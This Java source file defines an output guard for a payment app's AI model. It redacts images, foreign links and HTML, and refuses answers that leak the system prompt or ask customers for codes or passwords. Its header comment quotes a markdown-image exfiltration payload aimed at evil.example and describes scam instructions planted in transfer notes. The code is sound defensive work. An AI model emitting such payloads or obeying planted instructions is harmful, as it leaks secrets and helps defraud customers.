package dev.fortpay.assistant.guard;

import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Last wall, on the answer (OWASP LLM05 improper output handling, LLM07 system prompt leakage):
 * - an answer that repeats the instructions is replaced by a refusal (SystemPrompt.leaksInto);
 * - markdown images are removed: an app that shows ![x](https://evil.example/?d=SECRET) sends SECRET to evil.example
 *   the moment the picture loads, with no click (data exfiltration);
 * - links to any site but FortPay's own become "[link removed]" (phishing: "verify your account at ...");
 * - HTML tags are removed, in case a client ever shows the answer as HTML;
 * - an answer that asks the customer for a login code, authenticator code, PIN or password is replaced by a refusal:
 *   FortPay never asks for those, so such an answer can only be a scam someone planted (in a transfer note, say).
 * The checks don't depend on the model behaving, so they hold even when the model is completely fooled.
 */
public final class OutputGuard {

    public static final String REFUSAL = "Sorry, I can't share that.";
    private static final Pattern IMAGE = Pattern.compile("!\\[[^\\]]*]\\([^)]*\\)");
    private static final Pattern URL = Pattern.compile("(?i)\\b(?:https?://|www\\.)([^/\\s)\\]>\"']+)[^\\s)\\]>\"']*");
    private static final Pattern HTML_TAG = Pattern.compile("<[^>]{1,200}>");
    private static final Pattern ASKS_FOR_SECRET = Pattern.compile(
            "(?is)\\b(share|send|tell|give|enter|type|read out|forward|reply with|respond with|provide)\\b.{0,60}"
            + "\\b(otp|one[- ]time|login code|verification code|authenticator|code|pin|password|passcode|cvv)\\b");

    private final SystemPrompt prompt;
    private final Set<String> allowedHosts;

    public OutputGuard(SystemPrompt prompt, Set<String> allowedHosts) {
        this.prompt = prompt;
        this.allowedHosts = Set.copyOf(allowedHosts);
    }

    /** What the customer may see. leaked() tells the caller to audit a blocked answer. */
    public Checked check(String answer) {
        if (prompt.leaksInto(answer) || ASKS_FOR_SECRET.matcher(answer).find()) {
            return new Checked(REFUSAL, true);
        }
        String clean = IMAGE.matcher(answer).replaceAll("[image removed]");
        clean = HTML_TAG.matcher(clean).replaceAll("");
        Matcher links = URL.matcher(clean);
        StringBuilder out = new StringBuilder();
        while (links.find()) {
            String host = links.group(1).toLowerCase(java.util.Locale.ROOT);
            String kept = allowedHosts.contains(host) ? Matcher.quoteReplacement(links.group()) : "[link removed]";
            links.appendReplacement(out, kept);
        }
        links.appendTail(out);
        return new Checked(out.toString(), false);
    }

    public record Checked(String text, boolean leaked) {
    }
}
